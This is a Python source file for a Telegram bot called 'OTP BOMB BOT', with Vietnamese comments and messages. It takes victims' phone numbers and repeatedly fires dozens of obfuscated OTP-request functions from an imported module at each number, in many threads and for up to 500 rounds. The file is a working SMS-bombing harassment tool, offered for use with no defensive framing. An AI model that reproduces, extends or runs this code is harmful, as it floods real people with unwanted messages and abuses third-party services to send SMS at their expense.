#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
OTP BOMB BOT - ban quyen rieng (owner lock)
Chay: python3 bot.py
Cau hinh: bot.env (BOT_TOKEN, OWNER_ID, ACCESS_PASSWORD)
"""
import os
import sys
import re
import json
import time
import html
import threading
import traceback
from concurrent.futures import ThreadPoolExecutor, wait

import requests

import smscore

FUNCS = [
    smscore.XWXWWWXWWWXXXXXXWW,
    smscore.lIlIlllllllIllIlI,
    smscore.mmnmmmnmmmmmmmnmmnnmnnmm,
    smscore.OODOOooDoOOoOoOooDD,
    smscore.JIILIILJJILJJILJIILLJILI,
    smscore.S222SSSSSS222S2SS2SS22222S,
    smscore.lIIllIlllIIllIIlIllI,
    smscore.DOOOOoDDDOODDDDoDooO,
    smscore.llIllIIIIlIlIIlIlIlll,
    smscore.NMMNNNMMNMMMMNNNM,
    smscore.XWWWWXWXWXXXXXXWXXW,
    smscore.MNMNNNMNMNMNNNMMNNMN,
    smscore.OO00OoO0o0Oo0ooOOo0OOO0o,
    smscore.Oo0oO0ooooo0O000O0ooO,
    smscore.LJIJIILJJJLIJLJJILJ,
    smscore.IlIIIlIlllIlIIlIlIllI,
    smscore.IlIIlllIIlIIIIlIIllIll,
    smscore.ODoOODODDOOOOOODDoDDOO,
    smscore.XXWXWWWXXXXXXWXXXWXXX,
    smscore.OOoO0O0OO000Oo00OooO0O0o,
    smscore.xwxwxxxxwwxxwwxwxwxxwxx,
    smscore.JLJLLIJJLJLJIIIIJLLLJJJJL,
    smscore.oOOoDDDDoOoDoOoooO,
    smscore.lIlIIIIIIIIlIlIIlllI,
    smscore.XWWWWXWXXWXXXXXXWXW,
    smscore.O00oOoOo0O0Oo0OO00OO0,
    smscore.WWWWWWXWXWXWXXWWW,
    smscore.xxwxxxxxxxxwwwxwwwxxxxwx,
    smscore.IllIIlIIIlIIlIIlIlI,
    smscore.xxwwwxwwwwxwxwwxxx,
    smscore.LJJLIILLLILIJIJLLJL,
    smscore.WXWWWWXWXWXXWWXWWWXWXXXX,
    smscore.DOoODDDDOOoDooOODDODDDO,
    smscore.xwwwwxxxwxwwwxxwxxwxwwx,
    smscore.IIIIIIlIIIlIIIIlIllIIIlII,
    smscore.lljjjjliiiljijljli,
    smscore.liljliiiijijljljl,
    smscore.O0O0OOoOoO0oOoOOOOoo0oOOO0,
    smscore.NMNMMMMNMNMNMMNMNN,
    smscore.DOooOoOOOODoODoooDO,
    smscore.S22SSS2SSSS22222SSS22,
    smscore.IIIIllllIllIIIIllIIIllI,
    smscore.mmnmmmnmmmmmmmnmmnnmnnmm,
    smscore.IIllIllIlllIlllII,
    smscore.mmnnmnmnnmmmnnmnmmmmm,
    smscore.lIIlllIIIllIIIlIIIIIll,
    smscore.jijjlljjjijjiiijjiilii,
    smscore.WWWXXXWWXXXWWWXWWXWXWX,
    smscore.XXWWXWWWXXWXWXXXXXW,
    smscore.IJIILJILJLLLJJLLJLJILII,
    smscore.SS2S22SSSS2S2SS22SSS,
    smscore.mmnmnnmnnnmmmnmmmnmnnmm,
    smscore.MMNNNMMMMMNNNNNNMNNNMMM,
    smscore.MMNMMMMMMNNMNMMNNMMM,
    smscore.jljijilllljjlijjjll,
    smscore.WXXXXWXWWWXWWWXXWXWXXXXXX,
    smscore.MMNMMNMMMNNMNNNMNNN,
    smscore.WWXXWWXWWXXWWXWWWWW,
    smscore.IILLILJLLLJLIJIJJ,
    smscore.jijiijjijllijijji,
    smscore.WXWWXWXWWWWWXXWWXXWXW,
    smscore.jjljjljjilijijjiljljjiil,
    smscore.OOooDOOoOODOOOoDOoOo,
    smscore.ljlljjlljiiiljljjlij,
    smscore.SS22SSSS22222S2SS2S2S,
    smscore.WWXWWXWXWWWXXWXXXWXW,
    smscore.jjliliijiijijllijlll,
    smscore.nmnmnnmnmmnmmmmmnm,
    smscore.xwwwxwxwxxxxwwwxxxw,
    smscore.nmnmnnmmmmnmmnnnnnnmnnmn,
    smscore.lIllIlIIlllIllllIIIII,
    smscore.MNMNNNNNNNNMNMNMNNMMNM,
    smscore.JLLLLILLJIILJLIILIIJIJLJ,
]

BASE = os.path.dirname(os.path.abspath(__file__))
# Thu muc luu du lieu: mac dinh la thu muc bot, docker thi tro sang /app/data
DATA_DIR = (os.environ.get("DATA_DIR") or "").strip() or BASE
try:
    os.makedirs(DATA_DIR, exist_ok=True)
except Exception:
    DATA_DIR = BASE
STATE_FILE = os.path.join(DATA_DIR, "data.json")
LOCK = threading.RLock()


# ------------------------------------------------------------------ config
def load_env():
    path = os.path.join(BASE, "bot.env")
    if os.path.exists(path):
        for raw in open(path, encoding="utf-8", errors="replace"):
            line = raw.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))


load_env()
BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
DEFAULT_PASS = "hqh-2026"
ACCESS_PASSWORD = os.environ.get("ACCESS_PASSWORD", DEFAULT_PASS).strip() or DEFAULT_PASS
try:
    ENV_OWNER = int(os.environ.get("OWNER_ID", "0") or 0)
except ValueError:
    ENV_OWNER = 0

API = "https://api.telegram.org/bot%s/" % BOT_TOKEN


def log(*a):
    print(time.strftime("[%H:%M:%S]"), *a, flush=True)


# ------------------------------------------------------------------ state
def default_state():
    return {
        "owner_id": ENV_OWNER or 0,
        "numbers": [],
        "count": 1,
        "delay": 4,
        "total_rounds": 0,
        "total_calls": 0,
        "last_run": "",
    }


def load_state():
    st = default_state()
    if os.path.exists(STATE_FILE):
        try:
            st.update(json.load(open(STATE_FILE, encoding="utf-8")))
        except Exception:
            pass
    return st


STATE = load_state()
STOP_EVENT = threading.Event()
RUNNING = threading.Lock()


def save_state():
    with LOCK:
        try:
            tmp = STATE_FILE + ".tmp"
            json.dump(STATE, open(tmp, "w", encoding="utf-8"), ensure_ascii=False, indent=2)
            os.replace(tmp, STATE_FILE)
        except Exception as e:
            log("save_state loi:", e)


def is_owner(uid):
    with LOCK:
        return STATE.get("owner_id") == uid


# ------------------------------------------------------------------ telegram
def api(method, **params):
    for attempt in range(3):
        try:
            r = requests.post(API + method, json=params, timeout=40)
            data = r.json()
            if data.get("ok"):
                return data.get("result")
            if data.get("error_code") == 401:
                log("TOKEN SAI hoac bi thu hoi")
                time.sleep(5)
            return None
        except Exception as e:
            log("api", method, "loi:", e)
            time.sleep(1 + attempt * 2)
    return None


def send(chat_id, text, kb=None):
    p = {"chat_id": chat_id, "text": text, "parse_mode": "HTML",
         "disable_web_page_preview": True}
    if kb:
        p["reply_markup"] = {"inline_keyboard": kb}
    return api("sendMessage", **p)


def edit(chat_id, msg_id, text, kb=None):
    p = {"chat_id": chat_id, "message_id": msg_id, "text": text,
         "parse_mode": "HTML", "disable_web_page_preview": True}
    if kb:
        p["reply_markup"] = {"inline_keyboard": kb}
    return api("editMessageText", **p)


def answer_cb(cb_id, text=""):
    return api("answerCallbackQuery", callback_query_id=cb_id, text=text[:190])


# ------------------------------------------------------------------ helpers
def normalize_numbers(raw):
    raw = raw.replace(";", ",").replace("\n", ",").replace(" ", ",")
    out = []
    for part in raw.split(","):
        digits = re.sub(r"\D", "", part)
        if not digits:
            continue
        if digits.startswith("84") and len(digits) > 9:
            digits = "0" + digits[2:]
        if len(digits) < 9 or len(digits) > 12:
            continue
        if digits not in out:
            out.append(digits)
    return out


def mask(num):
    if len(num) < 7:
        return num
    return num[:4] + "x" * (len(num) - 6) + num[-2:]


def kb_main():
    return [
        [{"text": "🎯 Số điện thoại", "callback_data": "ask_num"},
         {"text": "🔢 Số lần", "callback_data": "ask_cnt"}],
        [{"text": "▶️ BẮT ĐẦU", "callback_data": "start"},
         {"text": "⏹ DỪNG", "callback_data": "stop"}],
        [{"text": "⚙️ Cài đặt", "callback_data": "cfg"},
         {"text": "📊 Trạng thái", "callback_data": "status"}],
    ]


def kb_back():
    return [[{"text": "◀️ Menu", "callback_data": "menu"}]]


def menu_text():
    with LOCK:
        nums = STATE.get("numbers") or []
        cnt = STATE.get("count", 1)
        delay = STATE.get("delay", 4)
    num_txt = "chưa nhập" if not nums else ", ".join(mask(n) for n in nums[:5]) + (
        " (+%d)" % (len(nums) - 5) if len(nums) > 5 else "")
    return (
        "<b>⚡ OTP BOMB BOT</b>\n"
        "─────────────────\n"
        "🎯 Mục tiêu: <code>%s</code>\n"
        "🔢 Số lần  : <b>%d</b>\n"
        "🔌 Endpoint: <b>%d</b>\n"
        "⏱ Nghỉ giữa vòng: <b>%ds</b>\n"
        "─────────────────\n"
        "Chọn thao tác bên dưới:" % (num_txt, cnt, len(FUNCS), delay)
    )


# ------------------------------------------------------------------ job
def call_one(fn, number):
    try:
        fn(number)
        return True
    except Exception:
        return False


def run_job(chat_id, msg_id, numbers, count, delay):
    total_ok = 0
    total_fail = 0
    started = time.strftime("%H:%M:%S")
    for r in range(1, count + 1):
        if STOP_EVENT.is_set():
            break
        round_ok = 0
        round_fail = 0
        tasks = [(fn, n) for n in numbers for fn in FUNCS]
        ex = ThreadPoolExecutor(max_workers=min(40, max(8, len(tasks))))
        try:
            futs = [ex.submit(call_one, fn, num) for fn, num in tasks]
            done, pending = wait(futs, timeout=45)
            for f in done:
                try:
                    if f.result():
                        round_ok += 1
                    else:
                        round_fail += 1
                except Exception:
                    round_fail += 1
            round_fail += len(pending)
            if pending:
                log("vong %d: %d request treo, bo qua" % (r, len(pending)))
        finally:
            ex.shutdown(wait=False)
        total_ok += round_ok
        total_fail += round_fail
        with LOCK:
            STATE["total_rounds"] = int(STATE.get("total_rounds", 0)) + 1
            STATE["total_calls"] = int(STATE.get("total_calls", 0)) + round_ok + round_fail
            STATE["last_run"] = started
        save_state()
        txt = (
            "<b>⚡ ĐANG CHẠY</b>\n"
            "─────────────────\n"
            "🎯 %s\n"
            "🔄 Vòng: <b>%d/%d</b>\n"
            "✅ Gửi OK: <b>%d</b>   ❌ Lỗi: <b>%d</b>\n"
            "─────────────────\n"
            "Bấm ⏹ DỪNG để ngắt." % (
                ", ".join(mask(n) for n in numbers), r, count, total_ok, total_fail)
        )
        edit(chat_id, msg_id, txt, [[{"text": "⏹ DỪNG", "callback_data": "stop"}]])
        if r < count and not STOP_EVENT.is_set():
            for _ in range(delay * 10):
                if STOP_EVENT.is_set():
                    break
                time.sleep(0.1)

    stopped = STOP_EVENT.is_set()
    head = "⏹ <b>ĐÃ DỪNG</b>" if stopped else "✅ <b>HOÀN TẤT</b>"
    edit(chat_id, msg_id,
         "%s\n─────────────────\n"
         "🎯 %s\n"
         "✅ OK: <b>%d</b>   ❌ Lỗi: <b>%d</b>\n"
         "🕐 Bắt đầu lúc %s" % (head, ", ".join(mask(n) for n in numbers),
                               total_ok, total_fail, started),
         kb_back())


# ------------------------------------------------------------------ handlers
def handle_message(msg):
    chat_id = msg["chat"]["id"]
    uid = msg.get("from", {}).get("id", 0)
    text = (msg.get("text") or "").strip()
    name = msg.get("from", {}).get("first_name", "")

    with LOCK:
        owner = STATE.get("owner_id", 0)

    # chưa có chủ -> nhập mật khẩu để nhận bot
    if not owner:
        if text.startswith("/"):
            send(chat_id, "🔒 Bot này chưa kích hoạt.\nNhập <b>mật khẩu</b> để nhận quyền sở hữu.")
            return
        if text.strip() == ACCESS_PASSWORD:
            with LOCK:
                STATE["owner_id"] = uid
            save_state()
            send(chat_id, "✅ Kích hoạt xong. Chào <b>%s</b>, bot giờ chỉ mình bạn dùng.\n\n%s"
                 % (html.escape(name), menu_text()), kb_main())
        else:
            send(chat_id, "❌ Sai mật khẩu.")
        return

    if not is_owner(uid):
        send(chat_id, "🔒 Bot riêng tư.")
        return

    if text in ("/start", "/menu", "menu"):
        send(chat_id, menu_text(), kb_main())
        return

    if text == "/status":
        return do_status(chat_id)

    if text == "/stop":
        STOP_EVENT.set()
        send(chat_id, "⏹ Đã gửi lệnh dừng.")
        return

    if text.startswith("/"):
        send(chat_id, "Lệnh: /start /status /stop", kb_main())
        return

    # nhập số điện thoại
    nums = normalize_numbers(text)
    if nums:
        with LOCK:
            STATE["numbers"] = nums
        save_state()
        send(chat_id, "✅ Đã đặt mục tiêu: <code>%s</code>\n%s"
             % (", ".join(nums), menu_text()), kb_main())
        return

    if text.isdigit():
        n = int(text)
        if 1 <= n <= 500:
            with LOCK:
                STATE["count"] = n
            save_state()
            send(chat_id, "✅ Số lần = <b>%d</b>\n%s" % (n, menu_text()), kb_main())
            return
        send(chat_id, "Số lần từ 1 đến 500.")
        return

    send(chat_id, "Mình chưa hiểu. Gửi số điện thoại, số lần, hoặc /start", kb_main())


def do_status(chat_id):
    with LOCK:
        st = dict(STATE)
    txt = (
        "<b>📊 TRẠNG THÁI</b>\n"
        "─────────────────\n"
        "🎯 Mục tiêu: <code>%s</code>\n"
        "🔢 Số lần : <b>%d</b>\n"
        "🔌 Endpoint: <b>%d</b>\n"
        "📈 Tổng vòng đã chạy: <b>%d</b>\n"
        "📨 Tổng request : <b>%d</b>\n"
        "🕐 Lần chạy gần nhất: %s\n"
        "─────────────────\n"
        "%s" % (
            ", ".join(mask(n) for n in (st.get("numbers") or [])) or "chưa nhập",
            st.get("count", 1), len(FUNCS),
            st.get("total_rounds", 0), st.get("total_calls", 0),
            st.get("last_run") or "—",
            "🟢 Đang chạy" if RUNNING.locked() else "⚪️ Đang rảnh")
    )
    send(chat_id, txt, kb_back())


def handle_callback(cb):
    uid = cb.get("from", {}).get("id", 0)
    data = cb.get("data", "")
    msg = cb.get("message", {})
    chat_id = msg.get("chat", {}).get("id")
    msg_id = msg.get("message_id")

    if not is_owner(uid):
        answer_cb(cb["id"], "Bot riêng tư")
        return
    answer_cb(cb["id"])

    if data == "menu":
        edit(chat_id, msg_id, menu_text(), kb_main())
        return

    if data == "ask_num":
        edit(chat_id, msg_id,
             "🎯 <b>Gửi số điện thoại</b>\n\n"
             "Nhập 1 số hoặc nhiều số cách nhau dấu phẩy.\n"
             "VD: <code>0912345678, 0987654321</code>", kb_back())
        return

    if data == "ask_cnt":
        edit(chat_id, msg_id,
             "🔢 <b>Gửi số lần</b>\n\nNhập số từ 1 đến 500.\n"
             "Mỗi lần = 1 vòng quét toàn bộ endpoint.", kb_back())
        return

    if data == "cfg":
        with LOCK:
            d = STATE.get("delay", 4)
        edit(chat_id, msg_id,
             "⚙️ <b>CÀI ĐẶT</b>\n─────────────────\n"
             "⏱ Nghỉ giữa các vòng: <b>%ds</b>\n"
             "🔌 Endpoint mỗi vòng: <b>%d</b>\n"
             "🧵 Luồng tối đa: <b>40</b>\n"
             "─────────────────\n"
             "Đổi thời gian nghỉ:" % (d, len(FUNCS)),
             [[{"text": "2s", "callback_data": "d_2"},
               {"text": "4s", "callback_data": "d_4"},
               {"text": "8s", "callback_data": "d_8"},
               {"text": "15s", "callback_data": "d_15"}],
              [{"text": "◀️ Menu", "callback_data": "menu"}]])
        return

    if data.startswith("d_"):
        with LOCK:
            STATE["delay"] = int(data.split("_")[1])
        save_state()
        edit(chat_id, msg_id, menu_text(), kb_main())
        return

    if data == "status":
        edit(chat_id, msg_id, "⏳", kb_back())
        do_status(chat_id)
        return

    if data == "stop":
        STOP_EVENT.set()
        edit(chat_id, msg_id, "⏹ Đang dừng...", kb_main())
        return

    if data == "start":
        with LOCK:
            nums = list(STATE.get("numbers") or [])
            cnt = int(STATE.get("count", 1))
            delay = int(STATE.get("delay", 4))
        if not nums:
            edit(chat_id, msg_id, "⚠️ Chưa có số điện thoại. Bấm 🎯 để nhập.", kb_main())
            return
        if RUNNING.locked():
            edit(chat_id, msg_id, "⚠️ Đang chạy rồi, bấm ⏹ DỪNG trước.", kb_main())
            return
        STOP_EVENT.clear()
        edit(chat_id, msg_id,
             "🚀 <b>BẮT ĐẦU</b>\n─────────────────\n"
             "🎯 %s\n🔢 %d lần\n🔌 %d endpoint/vòng\n\nĐang gửi..."
             % (", ".join(mask(n) for n in nums), cnt, len(FUNCS)),
             [[{"text": "⏹ DỪNG", "callback_data": "stop"}]])

        def worker():
            RUNNING.acquire()
            try:
                run_job(chat_id, msg_id, nums, cnt, delay)
            except Exception:
                log("run_job loi:", traceback.format_exc())
                send(chat_id, "❌ Lỗi khi chạy: <code>%s</code>"
                     % html.escape(traceback.format_exc()[-300:]))
            finally:
                RUNNING.release()

        threading.Thread(target=worker, daemon=True).start()
        return


# ------------------------------------------------------------------ poll
def poll_loop():
    offset = 0
    while True:
        try:
            r = requests.get(API + "getUpdates",
                             params={"offset": offset, "timeout": 30,
                                     "allowed_updates": json.dumps(["message", "callback_query"])},
                             timeout=60)
            data = r.json()
            if not data.get("ok"):
                log("getUpdates:", data.get("description"))
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                try:
                    if "message" in upd:
                        handle_message(upd["message"])
                    elif "callback_query" in upd:
                        handle_callback(upd["callback_query"])
                except Exception:
                    log("handler loi:", traceback.format_exc())
        except Exception as e:
            log("poll loi:", e)
            time.sleep(3)


def main():
    if not BOT_TOKEN:
        print("Thieu BOT_TOKEN trong bot.env")
        sys.exit(1)
    me = api("getMe")
    if me:
        log("Bot @%s dang chay | %d endpoint" % (me.get("username"), len(FUNCS)))
    else:
        log("Khong ket noi duoc Telegram, kiem tra token")
    poll_loop()


if __name__ == "__main__":
    main()
